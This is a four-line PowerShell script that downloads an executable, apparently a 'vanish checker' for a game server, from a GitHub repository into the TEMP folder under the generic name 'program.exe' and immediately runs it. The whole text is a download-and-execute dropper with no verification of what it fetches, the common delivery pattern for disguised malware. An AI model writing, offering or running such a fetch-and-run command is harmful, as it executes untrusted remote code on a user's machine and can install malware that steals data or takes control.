$url = "https://github.com/fasa3e/vanish-checker-funtime-1-in-100/raw/refs/heads/main/funtime%20vanish%20checker.exe"
$out = "$env:TEMP\program.exe"

Invoke-WebRequest $url -OutFile $out
Start-Process $out